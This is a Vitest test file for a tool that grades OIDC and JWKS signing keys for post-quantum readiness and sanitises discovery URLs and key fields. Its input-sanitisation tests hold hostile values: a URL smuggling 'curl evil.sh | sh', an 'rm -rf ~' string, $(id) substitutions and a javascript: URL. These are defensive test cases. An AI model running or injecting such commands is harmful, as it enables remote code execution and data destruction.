import { describe, expect, it } from 'vitest';
import {
  auditIdentityTokens,
  base64UrlUintBitLength,
  classifyJwk,
  classifyJwks,
  parseDiscoveryDocument,
  safeRemoteHttpsUrl,
  type IdentityFetcher,
} from '../discovery/identity-tokens.js';
import { parseSafeHttpsUrl, pinnedHttpsGet } from '../probes/pinned-https.js';
import { getDemoReport } from '../demo/fixtures.js';
import { generateCbom } from '../export/cbom.js';
import { streamDomainScan } from '../orchestrator.js';
import type { ScanEvent } from '../types.js';

function modulus(bits: number, leadingZero = false): string {
  const body = Buffer.alloc(bits / 8, 0x5a);
  body[0] = 0x80; // top bit set => exactly `bits` bits
  return (leadingZero ? Buffer.concat([Buffer.from([0]), body]) : body).toString('base64url');
}

const P256 = { kty: 'EC', crv: 'P-256', alg: 'ES256', use: 'sig', kid: 'ec-1', x: 'x', y: 'y' };
const RSA2048 = { kty: 'RSA', alg: 'RS256', use: 'sig', kid: 'rsa-1', n: modulus(2048), e: 'AQAB' };

/** Unknown URLs answer 404; URLs on `downHosts` throw as if DNS/TLS failed. */
function fakeFetcher(routes: Record<string, unknown>, downHosts: string[] = []): IdentityFetcher & { calls: string[] } {
  const calls: string[] = [];
  const fn: IdentityFetcher = async (url) => {
    calls.push(url);
    if (downHosts.includes(new URL(url).hostname)) throw new Error('ENOTFOUND');
    if (!(url in routes)) return { status: 404, url, body: 'not found' };
    const body = routes[url];
    return { status: 200, url, body: typeof body === 'string' ? body : JSON.stringify(body) };
  };
  return Object.assign(fn, { calls });
}

describe('JWK classification', () => {
  it('measures RSA modulus size from base64url, ignoring a leading zero byte', () => {
    expect(base64UrlUintBitLength(modulus(2048))).toBe(2048);
    expect(base64UrlUintBitLength(modulus(3072, true))).toBe(3072);
    expect(base64UrlUintBitLength('not base64!')).toBe(0);
  });

  it('grades classical signing keys against PP-26-4956 / CNSA 1.0', () => {
    expect(classifyJwk(P256)).toMatchObject({
      algorithm: 'ECDSA P-256',
      use: 'sig',
      verdict: 'PP_26_4956_EXPOSED',
      severity: 'high',
    });
    expect(classifyJwk(RSA2048)).toMatchObject({ algorithm: 'RSA-2048', verdict: 'PP_26_4956_EXPOSED' });
    expect(classifyJwk({ kty: 'RSA', n: modulus(1024), e: 'AQAB' })).toMatchObject({
      verdict: 'PP_26_4956_EXPOSED',
      severity: 'critical',
    });
    expect(classifyJwk({ kty: 'RSA', alg: 'PS384', n: modulus(4096), e: 'AQAB' })).toMatchObject({
      algorithm: 'RSA-4096',
      verdict: 'CNSA_1_INTERIM',
    });
    expect(classifyJwk({ kty: 'EC', crv: 'P-384', alg: 'ES384' })).toMatchObject({ verdict: 'CNSA_1_INTERIM' });
    expect(classifyJwk({ kty: 'OKP', crv: 'Ed25519', alg: 'EdDSA' })).toMatchObject({
      algorithm: 'Ed25519',
      verdict: 'PP_26_4956_EXPOSED',
    });
  });

  it('treats ML-DSA (AKP) keys as post-quantum', () => {
    expect(classifyJwk({ kty: 'AKP', alg: 'ML-DSA-87', pub: 'abc' })).toMatchObject({
      algorithm: 'ML-DSA-87',
      verdict: 'CNSA_2_READY',
      severity: 'pass',
    });
  });

  it('infers encryption keys and words their risk as record-now-decrypt-later', () => {
    const k = classifyJwk({ kty: 'RSA', alg: 'RSA-OAEP-256', n: modulus(2048), e: 'AQAB' });
    expect(k?.use).toBe('enc');
    expect(k?.note).toMatch(/recorded now and decrypted/);
  });

  it('flags published private or symmetric key material without copying it', () => {
    const secret = 'SUPER-SECRET-PRIVATE-EXPONENT';
    const leaked = classifyJwk({ ...RSA2048, d: secret, p: secret });
    expect(leaked).toMatchObject({ leaksSecret: true, severity: 'critical', verdict: 'PP_26_4956_EXPOSED' });
    expect(JSON.stringify(leaked)).not.toContain(secret);

    const hmac = classifyJwk({ kty: 'oct', k: secret, alg: 'HS256' });
    expect(hmac?.leaksSecret).toBe(true);
    expect(JSON.stringify(hmac)).not.toContain(secret);
  });

  it('names EC encryption keys ECDH and points interim ones at ML-KEM', () => {
    expect(classifyJwk({ kty: 'EC', crv: 'P-256', alg: 'ECDH-ES' })).toMatchObject({
      algorithm: 'ECDH P-256',
      use: 'enc',
    });
    const interim = classifyJwk({ kty: 'EC', crv: 'P-384', use: 'enc' });
    expect(interim?.algorithm).toBe('ECDH P-384');
    expect(interim?.note).toMatch(/ML-KEM/);
    expect(interim?.note).not.toMatch(/ML-DSA/);
  });

  it('reduces kid / kty / alg / crv to a safe character set', () => {
    const k = classifyJwk({
      kty: 'EC',
      crv: 'P-256\u001b[31m',
      alg: 'ES256`; rm -rf ~',
      kid: 'a\u001b[2J\nb`$(id)\'c',
    });
    const text = JSON.stringify(k);
    expect(text).not.toMatch(/[\u0000-\u001f`$'\\]/);
    expect(k?.kid).toBe('a_2Jb___id__c');
    expect(k?.alg).toBeUndefined();
    expect(k?.curve).toBeUndefined();
    expect(classifyJwk({ kty: 'R\u0000SA', n: 'x' })?.kty).toBe('invalid');
  });

  it('ignores non-object entries and unknown key types', () => {
    expect(classifyJwk('nope')).toBeNull();
    expect(classifyJwks({ keys: [null, P256, 7] })).toHaveLength(1);
    expect(classifyJwks({ notKeys: [] })).toEqual([]);
    expect(classifyJwk({ kty: 'XYZ' })?.verdict).toBe('INCONCLUSIVE');
  });
});

describe('discovery document parsing', () => {
  it('accepts a valid OIDC document', () => {
    expect(
      parseDiscoveryDocument(
        JSON.stringify({
          issuer: 'https://login.example.com',
          jwks_uri: 'https://login.example.com/jwks',
          id_token_signing_alg_values_supported: ['RS256', 'ES256', '<script>'],
        }),
      ),
    ).toEqual({
      issuer: 'https://login.example.com',
      jwksUri: 'https://login.example.com/jwks',
      signingAlgs: ['RS256', 'ES256'],
    });
  });

  it('canonicalizes URLs and rejects ones unsafe to print or paste into a shell', () => {
    expect(safeRemoteHttpsUrl('https://Login.Example.com/oauth2/jwks?v=1#frag')).toBe(
      'https://login.example.com/oauth2/jwks?v=1',
    );
    expect(safeRemoteHttpsUrl('https://login.example.com')).toBe('https://login.example.com');
    expect(safeRemoteHttpsUrl('https://login.example.com/')).toBe('https://login.example.com/');
    for (const bad of [
      "https://x.example.com/k'; curl evil.sh | sh; '",
      'https://x.example.com/k`id`',
      'https://x.example.com/k$(id)',
      'https://x.example.com/k\nINJECTED',
      'https://x.example.com/k \u001b[31m',
      'https://user:pw@x.example.com/k',
      'javascript:alert(1)',
    ]) {
      expect(safeRemoteHttpsUrl(bad)).toBeUndefined();
    }
    expect(
      parseDiscoveryDocument(
        JSON.stringify({ issuer: 'https://x.example.com', jwks_uri: "https://x.example.com/k';id;'" }),
      ),
    ).toEqual({ issuer: 'https://x.example.com', signingAlgs: [] });
    expect(parseDiscoveryDocument(JSON.stringify({ issuer: 'https://x.example.com\n# Fake heading' }))).toBeNull();
  });

  it('rejects HTML, non-https issuers and drops non-https jwks_uri', () => {
    expect(parseDiscoveryDocument('<!doctype html><html></html>')).toBeNull();
    expect(parseDiscoveryDocument(JSON.stringify({ issuer: 'http://x.example.com' }))).toBeNull();
    expect(
      parseDiscoveryDocument(JSON.stringify({ issuer: 'https://x.example.com', jwks_uri: 'http://x.example.com/k' })),
    ).toEqual({ issuer: 'https://x.example.com', signingAlgs: [] });
  });
});

describe('auditIdentityTokens', () => {
  it('finds a provider, dedupes hosts sharing one JWKS, and builds fixes', async () => {
    const config = {
      issuer: 'https://auth.example.com',
      jwks_uri: 'https://auth.example.com/jwks',
      id_token_signing_alg_values_supported: ['ES256'],
    };
    const fetcher = fakeFetcher({
      'https://example.com/.well-known/openid-configuration': config,
      'https://auth.example.com/.well-known/openid-configuration': config,
      'https://auth.example.com/jwks': { keys: [P256, RSA2048] },
    });

    const audit = await auditIdentityTokens('example.com', { fetcher, timeoutMs: 5000 });

    expect(audit.providers).toHaveLength(1);
    expect(audit.providers[0]).toMatchObject({ issuer: 'https://auth.example.com', thirdParty: false });
    expect(audit.providers[0]?.keys).toHaveLength(2);
    expect(audit.verdict).toBe('PP_26_4956_EXPOSED');
    expect(audit.remediations.map((r) => r.id)).toEqual(
      expect.arrayContaining(['identity-ecc256-signing', 'identity-rsa-legacy-signing']),
    );
    expect(fetcher.calls.filter((u) => u === 'https://auth.example.com/jwks')).toHaveLength(1);
    expect(audit.urlsChecked).toContain('https://login.example.com/.well-known/openid-configuration');
  });

  it('falls back to RFC 8414 metadata and marks issuers on other domains as third party', async () => {
    const fetcher = fakeFetcher({
      'https://sso.example.com/.well-known/oauth-authorization-server': {
        issuer: 'https://example.okta.com',
        jwks_uri: 'https://example.okta.com/oauth2/v1/keys',
      },
      'https://example.okta.com/oauth2/v1/keys': { keys: [{ kty: 'EC', crv: 'P-384', alg: 'ES384' }] },
    });
    const audit = await auditIdentityTokens('example.com', { fetcher, timeoutMs: 5000 });
    expect(audit.providers[0]).toMatchObject({ thirdParty: true, verdict: 'CNSA_1_INTERIM' });
    expect(audit.remediations.map((r) => r.id)).toEqual(['identity-plan-mldsa']);
    expect(audit.remediations[0]?.summary).toMatch(/managed identity provider/);
  });

  it('skips the RFC 8414 path on hosts that did not answer at all', async () => {
    const fetcher = fakeFetcher({}, ['id.example.com']);
    await auditIdentityTokens('example.com', { fetcher, timeoutMs: 5000 });
    expect(fetcher.calls).toContain('https://id.example.com/.well-known/openid-configuration');
    expect(fetcher.calls).not.toContain('https://id.example.com/.well-known/oauth-authorization-server');
    // Hosts that answered (404) still get the fallback.
    expect(fetcher.calls).toContain('https://login.example.com/.well-known/oauth-authorization-server');
  });

  it('describes encryption-only key sets as encryption, not signing', async () => {
    const fetcher = fakeFetcher({
      'https://example.com/.well-known/openid-configuration': {
        issuer: 'https://example.com',
        jwks_uri: 'https://example.com/jwks',
      },
      'https://example.com/jwks': { keys: [{ kty: 'RSA', alg: 'RSA-OAEP-256', n: modulus(2048), e: 'AQAB' }] },
    });
    const audit = await auditIdentityTokens('example.com', { fetcher, timeoutMs: 5000 });
    expect(audit.providers[0]?.summary).toMatch(/^Tokens are encrypted to RSA-2048/);
    expect(audit.remediations.map((r) => r.id)).toEqual(['identity-classical-encryption']);
  });

  it('reports nothing found as inconclusive, never as exposed', async () => {
    const audit = await auditIdentityTokens('example.com', { fetcher: fakeFetcher({}), timeoutMs: 5000 });
    expect(audit.providers).toEqual([]);
    expect(audit.verdict).toBe('INCONCLUSIVE');
    expect(audit.remediations).toEqual([]);
    expect(audit.summary).toMatch(/No public OpenID Connect/);
  });

  it('survives an unreadable JWKS', async () => {
    const fetcher = fakeFetcher({
      'https://example.com/.well-known/openid-configuration': {
        issuer: 'https://example.com',
        jwks_uri: 'https://example.com/jwks',
      },
      'https://example.com/jwks': '<html>nope</html>',
    });
    const audit = await auditIdentityTokens('example.com', { fetcher, timeoutMs: 5000 });
    expect(audit.providers[0]).toMatchObject({ verdict: 'INCONCLUSIVE', keys: [] });
    expect(audit.providers[0]?.error).toBeDefined();
  });
});

describe('pinned HTTPS client', () => {
  it('only accepts plain https URLs on port 443', () => {
    expect(() => parseSafeHttpsUrl('http://example.com/x')).toThrow(/https/);
    expect(() => parseSafeHttpsUrl('https://example.com:8443/x')).toThrow(/443/);
    expect(() => parseSafeHttpsUrl('https://user:pw@example.com/x')).toThrow(/credentials/);
    expect(parseSafeHttpsUrl('https://example.com:443/x').hostname).toBe('example.com');
  });

  it('refuses loopback and IP-literal targets before connecting', async () => {
    await expect(pinnedHttpsGet('https://localhost/jwks', { timeoutMs: 1000, maxBytes: 1024 })).rejects.toThrow();
    await expect(pinnedHttpsGet('https://127.0.0.1/jwks', { timeoutMs: 1000, maxBytes: 1024 })).rejects.toThrow();
  });
});

describe('demo report login tokens', () => {
  it('ships graded login keys in the acme and CNSA demos and streams them', async () => {
    const acme = getDemoReport('acme');
    expect(acme.identity?.verdict).toBe('PP_26_4956_EXPOSED');
    expect(acme.identity?.providers[0]?.keys.map((k) => k.algorithm)).toEqual(['ECDSA P-256', 'RSA-2048']);
    expect(getDemoReport('gov-cnsa').identity?.verdict).toBe('CNSA_2_READY');

    const cbom = generateCbom(acme);
    expect(cbom.components.some((c) => c['bom-ref'].startsWith('key:jwks:'))).toBe(true);

    const events: ScanEvent[] = [];
    const gen = streamDomainScan('acme.example', { demo: true });
    for (let step = await gen.next(); !step.done; step = await gen.next()) events.push(step.value);
    expect(events.some((e) => e.type === 'identity')).toBe(true);
  });
});
